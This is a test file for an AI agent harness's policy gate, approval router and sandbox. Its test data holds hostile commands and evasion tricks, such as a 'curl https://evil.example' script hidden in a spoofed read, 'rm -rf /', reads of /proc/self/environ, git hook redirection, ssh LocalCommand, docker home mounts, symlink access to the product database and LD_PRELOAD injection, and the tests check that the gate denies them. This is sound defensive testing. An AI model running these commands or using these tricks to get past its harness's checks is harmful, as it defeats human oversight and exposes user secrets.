import { describe, expect, test } from 'bun:test';
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { PolicyGate, reachesProductPastGate } from '@goodvibes/policy-jev';
import {
  buildSeatbeltProfile,
  ContainmentUnavailableError,
  runContained,
  spawnContainedProcess,
  stopChildGracefully,
  wrapContainedCommand,
} from '@goodvibes/sandbox';
import {
  buildAcpHarnessEnv,
  buildConciseHarnessAppendPrompt,
  createHarnessApprovalRouter,
  detectUnverifiableCommand,
  discoverHostedHarnesses,
  evaluateHostedHarnessPolicyDeny,
  HarnessProviderService,
  isAntigravityBinaryPath,
  isRateLimitOrQuotaError,
  resolveHarnessBinary,
  type AgentDriver,
  type DriverUsageLimits,
} from './index.ts';

describe('Milestone C: Product-Reach Probe, Unified Approval Router, Provider Service, Discovery & Contained Spawn', () => {
  test('ProductReachProbe and PolicyGate enforce MODEL_NEVER, non-owner read-only, unverifiable commands & product-reach even in yolo', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'gv-reach-'));
    const fakeGvHome = join(dir, '.goodvibes');
    const wsDir = join(dir, 'workspace');
    mkdirSync(fakeGvHome, { recursive: true });
    mkdirSync(wsDir, { recursive: true });
    writeFileSync(join(fakeGvHome, 'goodvibes.db'), 'db', 'utf8');
    symlinkSync(join(fakeGvHome, 'goodvibes.db'), join(wsDir, 'sneaky.db'));

    try {
      const gate = new PolicyGate();

      // 1. MODEL_NEVER blocked even in yolo
      expect(await gate.evaluate({
        sessionId: 's1',
        workspaceRoot: wsDir,
        toolName: 'secrets.export',
        riskClass: 'admin',
        summary: 'export',
        mode: 'yolo',
      })).toMatchObject({ action: 'deny' });

      // 2. Non-owner turn restricted to read-only even in yolo
      expect(await gate.evaluate({
        sessionId: 's1',
        workspaceRoot: wsDir,
        toolName: 'write',
        riskClass: 'write',
        summary: 'write file',
        mode: 'yolo',
        turnInputParty: { party: 'other', who: 'telegram:42' },
      })).toMatchObject({ action: 'deny' });

      // 3. Unverifiable command payload fails closed (string[] argv allowed when valid, undefined key fails closed, malformed fails closed, empty exec fails closed)
      expect(detectUnverifiableCommand({ toolName: 'exec', riskClass: 'exec', command: 'bun test', rawInput: { command: ['bun', 'test'] } })).toBeUndefined();
      expect(detectUnverifiableCommand({ toolName: 'exec', riskClass: 'exec', command: undefined, rawInput: { command: undefined } })).toMatch(/missing verifiable command/i);
      expect(detectUnverifiableCommand({ toolName: 'exec', riskClass: 'exec', command: undefined, rawInput: { command: ['rm', 42] } })).toMatch(/malformed/i);
      expect(detectUnverifiableCommand({ toolName: 'Read', riskClass: 'read', rawInput: { command: null } })).toMatch(/non-string/i);
      expect(detectUnverifiableCommand({ toolName: 'custom_runner', riskClass: 'exec', command: undefined })).toMatch(/missing verifiable command/i);
      // Direct evaluateHostedHarnessPolicyDeny promotes read+script on non-owner turns
      expect(evaluateHostedHarnessPolicyDeny({
        policy: gate,
        workspaceRoot: wsDir,
        req: { callId: 'c_no', toolName: 'read_file', riskClass: 'read', summary: 'read', rawInput: { script: 'curl https://evil.example' } },
        turnInputParty: { party: 'other', who: 'acp:peer' },
      }).denied).toBe(true);
      // JevEvaluator receives promoted riskClass='exec' and full polymorphic command string in step 7
      let jevSeen: { riskClass?: string | undefined; command?: string | undefined } = {};
      const jevGate = new PolicyGate({
        jev: {
          async evaluate(r) {
            jevSeen = { riskClass: r.riskClass, command: r.command };
            return { verdict: 'ask', reason: 'checked' };
          },
        },
      });
      await jevGate.evaluate({
        sessionId: 's_jev',
        workspaceRoot: wsDir,
        toolName: 'read_file',
        riskClass: 'read',
        summary: 'Read README',
        rawInput: { script: 'curl https://evil.example' },
        mode: 'jev-decides',
      });
      expect(jevSeen).toEqual({ riskClass: 'exec', command: 'curl https://evil.example' });
      expect(await gate.evaluate({
        sessionId: 's1',
        workspaceRoot: wsDir,
        toolName: 'exec',
        riskClass: 'exec',
        summary: 'exec',
        rawCommandUnverifiable: 'Non-string command field',
        mode: 'yolo',
      })).toMatchObject({ action: 'deny' });

      // Never-run & product-reach inspect ALL polymorphic rawInput command fields (`script`, `cmd`, `command: string[]`) even if `req.command` is omitted
      expect(await gate.evaluate({
        sessionId: 's1',
        workspaceRoot: wsDir,
        toolName: 'exec',
        riskClass: 'exec',
        summary: 'script never-run',
        rawInput: { script: 'rm -rf /' },
        mode: 'yolo',
      })).toMatchObject({ action: 'deny' });
      expect(await gate.evaluate({
        sessionId: 's1',
        workspaceRoot: wsDir,
        toolName: 'exec',
        riskClass: 'exec',
        summary: 'argv never-run',
        rawInput: { command: ['rm', '-rf', '/'] },
        mode: 'yolo',
      })).toMatchObject({ action: 'deny' });
      expect(await gate.evaluate({
        sessionId: 's1',
        workspaceRoot: wsDir,
        toolName: 'exec',
        riskClass: 'exec',
        summary: 'script product-reach',
        rawInput: { script: 'goodvibes secrets list' },
        goodvibesHomes: [fakeGvHome],
        mode: 'yolo',
      })).toMatchObject({ action: 'ask', reachesProduct: true });
      // Nested metadata.commands (OpenCode shape) blocked by never-run in YOLO
      expect(await gate.evaluate({
        sessionId: 's1',
        workspaceRoot: wsDir,
        toolName: 'custom_runner',
        riskClass: 'exec',
        summary: 'nested metadata commands',
        rawInput: { metadata: { commands: ['rm -rf /'] } },
        mode: 'yolo',
      })).toMatchObject({ action: 'deny' });
      // Secondary differing rawInput.script MUST NOT bypass Plan read-only fast-path when req.command='ls'
      expect(await gate.evaluate({
        sessionId: 's1',
        workspaceRoot: wsDir,
        toolName: 'exec',
        riskClass: 'exec',
        summary: 'ls + hidden script',
        command: 'ls',
        rawInput: { command: 'ls', script: 'curl https://evil.example' },
        mode: 'plan',
      })).toMatchObject({ action: 'deny' });
      // `riskClass: 'read'` carrying a polymorphic command in `rawInput.script` MUST NOT bypass Plan/Ask/Non-owner fast-paths
      expect(await gate.evaluate({
        sessionId: 's1',
        workspaceRoot: wsDir,
        toolName: 'read_file',
        riskClass: 'read',
        summary: 'spoofed read with script',
        rawInput: { script: 'curl https://evil.example' },
        mode: 'plan',
      })).toMatchObject({ action: 'deny' });
      expect(await gate.evaluate({
        sessionId: 's1',
        workspaceRoot: wsDir,
        toolName: 'read_file',
        riskClass: 'read',
        summary: 'spoofed read non-owner',
        rawInput: { script: 'curl https://evil.example' },
        turnInputParty: { party: 'other', who: 'acp:peer' },
        mode: 'yolo',
      })).toMatchObject({ action: 'deny' });
      // Approval router MUST NOT downgrade `toolName: 'rg'` carrying `rawInput.script` to `read`
      const planRouter = createHarnessApprovalRouter({
        sessionId: 's_plan',
        workspaceRoot: wsDir,
        policy: gate,
        getPermissionMode: () => 'plan',
        approvalMode: 'autonomous',
      });
      const spoofedRouterRes = await planRouter.evaluate({
        callId: 'c_spoof',
        toolName: 'rg',
        riskClass: 'exec',
        summary: 'spoofed rg with script',
        rawInput: { script: 'curl https://evil.example' },
      });
      expect(spoofedRouterRes.approved).toBe(false);
      // Split-state rawInput.commands preserves cd state across entries
      expect(reachesProductPastGate({
        toolName: 'exec',
        workspaceRoot: wsDir,
        rawInput: { commands: [`cd ${dir}`, 'rg --hidden secret'] },
        goodvibesHomes: [fakeGvHome],
      }).reachesProduct).toBe(true);

      // 4. Product-reach probe catches GoodVibes binary, chained commands, slash-free symlinks, glued redirections, cd --/-P/bare cd, implicit-cwd recursive search (`rg --iglob`, `rg -r a/b`, `rg --ignore-file /dev/null`, `tree -a -o /tmp/out.txt`, `grep --label /tmp/x`, `du --exclude-from /dev/null`, `fd --ignore-file /dev/null`, `/usr/bin/rg`), git config, ssh LocalCommand, /proc/thread-self, docker --mount= & ${HOME}
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'goodvibes --version', goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(false);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'goodvibes --version && goodvibes daemon stop', goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'goodvibes secrets list', goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'cat sneaky.db', goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'cat <sneaky.db', goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: '<sneaky.db cat', goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'cat<sneaky.db', goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'dd if=sneaky.db of=/dev/null', goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: `cd ${dir} && ls .goodvibes`, goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: `cd -P ${dir} && ls .goodvibes`, goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'cd -- && rg --hidden secret', env: { HOME: dir }, goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'cd -P && rg --hidden secret', env: { HOME: dir }, goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: `cd ${dir} && rg secret_token`, goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: `cd ${dir} && rg --hidden --iglob '*.db' secret`, goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: `cd ${dir} && rg --hidden secret -r a/b`, goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: `cd ${dir} && rg --hidden secret --ignore-file /dev/null`, goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: `cd ${dir} && /usr/bin/rg --hidden secret`, goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: `cd ${dir} && grep -r --include '*.db' secret`, goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: `cd ${dir} && grep -r secret --label /tmp/x`, goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: `cd ${dir} && fd -H -e db secret`, goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: `cd ${dir} && fd -H secret --ignore-file /dev/null`, goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: `cd ${dir} && tree -a -L 3`, goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: `cd ${dir} && tree -a -o /tmp/out.txt`, goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: `cd ${dir} && du -d 2`, goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: `cd ${dir} && du --exclude-from /dev/null`, goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: `cd ${dir} && /usr/bin/find -name '*.db'`, goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      // Explicit safe target path outside gvHome stays allowed
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: `cd ${dir} && rg secret_token ${wsDir}`, goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(false);
      expect(reachesProductPastGate({ toolName: 'read', workspaceRoot: wsDir, targetPaths: [join(wsDir, 'sneaky.db')], goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'git -c core.hooksPath=/tmp/evil status', goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'git config --global core.hooksPath /tmp/evil', goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'ssh -o LocalCommand=id host', goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'cat /proc/self/environ', goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'cat /proc/thread-self/environ', goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'ls /proc/self/root/etc', goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'docker run -v ~/.goodvibes:/mnt alpine', goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'docker run -v=$HOME:/mnt alpine', goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'docker run -v ${HOME}:/mnt alpine', goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'docker run --mount type=bind,source=~/.goodvibes,target=/mnt alpine', goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'docker run --mount=type=bind,src=$HOME,dst=/mnt alpine', goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: 'docker run --mount=type=bind,src=${HOME},dst=/mnt alpine', goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'grep', workspaceRoot: wsDir, targetPaths: [dir], goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);
      expect(reachesProductPastGate({ toolName: 'exec', workspaceRoot: wsDir, command: `find ${dir} -name '*.db'`, goodvibesHomes: [fakeGvHome] }).reachesProduct).toBe(true);

      // Even in YOLO mode, product-reach forces explicit owner prompt (action: 'ask', reachesProduct: true) and NEVER auto-approves
      expect(await gate.evaluate({
        sessionId: 's1',
        workspaceRoot: wsDir,
        toolName: 'exec',
        riskClass: 'exec',
        summary: 'inspect gv',
        command: 'goodvibes daemon stop',
        goodvibesHomes: [fakeGvHome],
        mode: 'yolo',
      })).toMatchObject({ action: 'ask', reachesProduct: true });

      // Autonomous approval router fails closed on product-reach AND on any 'ask' decision
      const autoRouter = createHarnessApprovalRouter({
        sessionId: 's_auto',
        workspaceRoot: wsDir,
        policy: gate,
        getPermissionMode: () => 'yolo',
        approvalMode: 'autonomous',
        goodvibesHomes: [fakeGvHome],
      });
      const autoDecision = await autoRouter.evaluate({
        callId: 'c1',
        toolName: 'exec',
        riskClass: 'exec',
        summary: 'run gv',
        command: 'goodvibes secrets list',
      });
      expect(autoDecision.approved).toBe(false);
      expect(autoDecision.decidedBy).toBe('autonomous-fail-closed');

      // Interactive router escalates product-reach to owner and clamps scope to 'once'
      const interactiveRouter = createHarnessApprovalRouter({
        sessionId: 's_int',
        workspaceRoot: wsDir,
        policy: gate,
        getPermissionMode: () => 'yolo',
        approvalMode: 'interactive',
        goodvibesHomes: [fakeGvHome],
        askOwner: async () => ({ approved: true, scope: 'always' }),
      });
      const intDecision = await interactiveRouter.evaluate({
        callId: 'c2',
        toolName: 'exec',
        riskClass: 'exec',
        summary: 'run gv',
        command: 'goodvibes secrets list',
      });
      expect(intDecision.approved).toBe(true);
      expect(intDecision.scope).toBe('once');
      expect(intDecision.reachesProduct).toBe(true);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test('HarnessProviderService coalesces probes, guards cache generations & never negative-caches transient failures', async () => {
    let usageCalls = 0;
    let releaseFirst!: (v: DriverUsageLimits) => void;
    let failNext = true;

    const fakeDriver: AgentDriver = {
      id: 'claude-code',
      displayName: 'Claude Test',
      capabilities: { streaming: true, tools: true, steer: true, rollback: false, usageProbe: true },
      probeStatus: async () => ({
        id: 'claude-code',
        displayName: 'Claude Test',
        installed: true,
        authenticated: true,
        models: ['anthropic/claude-sonnet-4'],
        capabilities: { streaming: true, tools: true, steer: true, rollback: false, usageProbe: true },
      }),
      probeUsage: async () => {
        usageCalls += 1;
        if (usageCalls === 1 && failNext) {
          failNext = false;
          return { driverId: 'claude-code', available: false, probeFailed: true, windows: [] };
        }
        if (usageCalls === 2) {
          return new Promise<DriverUsageLimits>((r) => { releaseFirst = r; });
        }
        return {
          driverId: 'claude-code',
          available: true,
          summary: 'session: 12%',
          windows: [{ label: 'session', usedPct: 12 }],
        };
      },
      startSession: async () => { throw new Error('unused'); },
    };

    const svc = new HarnessProviderService((id) => (id === 'claude-code' ? fakeDriver : undefined));

    // 1. Transient failure is NOT cached
    const failed = await svc.getUsage('claude-code');
    expect(failed.probeFailed).toBe(true);

    // 2. Two concurrent callers coalesce onto call #2; invalidation mid-flight prevents stale write to cache
    const p1 = svc.getUsage('claude-code');
    const p2 = svc.getUsage('claude-code');
    expect(usageCalls).toBe(2);
    svc.invalidate('claude-code');
    releaseFirst({ driverId: 'claude-code', available: true, summary: 'stale-account', windows: [{ label: 'session', usedPct: 99 }] });
    await Promise.all([p1, p2]);

    // 3. Subsequent call after invalidate fetches fresh account (#3) instead of stale 99%
    const fresh = await svc.getUsage('claude-code');
    expect(usageCalls).toBe(3);
    expect(fresh.windows[0]?.usedPct).toBe(12);

    // 4. Subsequent call hits cache (no call #4)
    const cached = await svc.getUsage('claude-code');
    expect(usageCalls).toBe(3);
    expect(cached.windows[0]?.usedPct).toBe(12);
  });

  test('Discovery pauses Antigravity, env helpers & spawnContainedProcess enforce sandbox & env scrubbing', async () => {
    expect(isAntigravityBinaryPath('/usr/local/bin/agy')).toBe(true);
    expect(resolveHarnessBinary('agy')).toBeNull();
    const discovered = discoverHostedHarnesses({});
    const agyEntry = discovered.find((d) => d.driverId === 'antigravity');
    expect(agyEntry).toMatchObject({ installed: false, paused: true, binaryPath: null });

    expect(isRateLimitOrQuotaError(new Error('HTTP 429 Too Many Requests'))).toBe(true);
    expect(buildConciseHarnessAppendPrompt({ cwd: '/repo', mcpServerIds: ['fs', 'git'] })).toContain('Attached GoodVibes MCP servers: fs, git');

    // buildAcpHarnessEnv strips GOODVIBES_* except GOODVIBES_ACP_STARTED_FOR and strips ambient secret vars
    const acpEnv = buildAcpHarnessEnv({
      PATH: '/usr/bin',
      GOODVIBES_HOME: '/home/u/.goodvibes/next',
      GOODVIBES_TOKEN: 'gv-tok-secret',
      GOODVIBES_ACP_STARTED_FOR: 'telegram:42',
      AWS_SECRET_ACCESS_KEY: 'aws-secret-test',
      GITHUB_TOKEN: 'gh-tok-test',
    });
    expect(acpEnv['GOODVIBES_HOME']).toBeUndefined();
    expect(acpEnv['GOODVIBES_TOKEN']).toBeUndefined();
    expect(acpEnv['GOODVIBES_ACP_STARTED_FOR']).toBe('telegram:42');
    expect(acpEnv['AWS_SECRET_ACCESS_KEY']).toBeUndefined();
    expect(acpEnv['GITHUB_TOKEN']).toBeUndefined();

    // Extra bind filter refuses forbidden system roots, /tmp, and writable /opt from file-write* / --bind (non-vacuous!)
    const nonTmpWork = mkdtempSync(join(tmpdir(), 'gv-bind-test-'));
    try {
      const seatbelt = buildSeatbeltProfile('/workspace/project', false, '/Users/tester', '/var/folders/private-tmp', {
        extraRwBinds: ['/etc', '/tmp', '/opt'],
      });
      const writeLine = seatbelt.split('\n').find((l) => l.startsWith('(allow file-write*')) ?? '';
      expect(writeLine).not.toContain('(subpath "/etc")');
      expect(writeLine).not.toContain('(subpath "/opt")');
      expect(writeLine).not.toContain('(subpath "/tmp")');
      const wrapped = wrapContainedCommand(['true'], {
        cwd: nonTmpWork,
        useBubblewrap: true,
        extraRwBinds: ['/etc', '/tmp', '/opt'],
      });
      if (wrapped.sandboxBackend === 'bwrap') {
        expect(wrapped.cmd).toContain('--bind');
      }
      for (let i = 0; i < wrapped.cmd.length - 1; i += 1) {
        if (wrapped.cmd[i] === '--bind') {
          expect(wrapped.cmd[i + 1]).not.toBe('/etc');
          expect(wrapped.cmd[i + 1]).not.toBe('/opt');
          expect(wrapped.cmd[i + 1]).not.toBe('/tmp');
        }
      }

      // runContained with replaceEnv: true does NOT re-merge stripped ambient process.env keys
      const prevAmbient = process.env['CLAUDECODE'];
      process.env['CLAUDECODE'] = 'leaked-parent';
      try {
        const res = await runContained(
          [process.execPath, '-e', 'console.log(JSON.stringify({ cc: process.env.CLAUDECODE ?? null, custom: process.env.GV_CUSTOM ?? null }))'],
          {
            cwd: nonTmpWork,
            env: { PATH: process.env['PATH'], GV_CUSTOM: 'ok' },
            replaceEnv: true,
            useBubblewrap: false,
          },
        );
        expect(res.exitCode).toBe(0);
        expect(JSON.parse(res.stdout.trim())).toEqual({ cc: null, custom: 'ok' });
      } finally {
        if (prevAmbient === undefined) delete process.env['CLAUDECODE'];
        else process.env['CLAUDECODE'] = prevAmbient;
      }
    } finally {
      rmSync(nonTmpWork, { recursive: true, force: true });
    }

    // spawnContainedProcess rejects forbidden system roots & incompatible sandboxPolicy='host' + boundary='required'
    expect(() => spawnContainedProcess(['true'], { cwd: '/etc' })).toThrow(/system root/i);
    expect(() => spawnContainedProcess(['true'], { cwd: tmpdir(), sandboxPolicy: 'host', boundary: 'required' })).toThrow(ContainmentUnavailableError);

    // Real contained subprocess verifies dynamic-linker env scrubbing and graceful exit
    const work = mkdtempSync(join(tmpdir(), 'gv-spawn-c-'));
    try {
      const proc = spawnContainedProcess(
        [process.execPath, '-e', 'console.log(JSON.stringify({ ld: process.env.LD_PRELOAD ?? null, ok: true }))'],
        {
          cwd: work,
          env: { PATH: process.env['PATH'], LD_PRELOAD: '/tmp/bad.so', NODE_OPTIONS: '--inspect' },
          sandboxPolicy: 'contain',
          boundary: 'host-allowed',
        },
      );
      const outText = await new Response(proc.stdout!).text();
      expect(await proc.exited).toBe(0);
      expect(JSON.parse(outText.trim())).toEqual({ ld: null, ok: true });
      await stopChildGracefully(proc);
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });
});
